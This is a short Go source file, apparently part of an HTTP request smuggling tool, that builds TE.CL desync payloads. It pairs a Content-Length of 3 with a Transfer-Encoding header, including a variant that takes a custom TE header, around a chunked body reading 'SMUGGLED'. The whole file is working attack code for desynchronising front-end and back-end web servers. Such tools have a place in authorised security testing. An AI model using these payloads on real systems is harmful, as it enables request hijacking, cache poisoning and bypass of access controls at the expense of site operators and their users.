package payloads

import "github.com/R0X4R/smuggler/pkg"

// teclBody is three bytes to a CL back-end and a full chunked body to a TE front-end.
const teclBody = "8\r\nSMUGGLED\r\n0\r\n\r\n"

// TECL sends teclBody through a TE front-end with the plain chunked header.
func TECL(t *pkg.Target, headers []string) []byte {
	return TECLWith(t, headers, "Transfer-Encoding: chunked")
}

// TECLWith sends teclBody through a TE front-end using the given TE header.
func TECLWith(t *pkg.Target, headers []string, te string) []byte {
	framing := "Content-Length: 3\r\n" + te + "\r\n"
	return []byte(head(t, headers, framing) + teclBody)
}
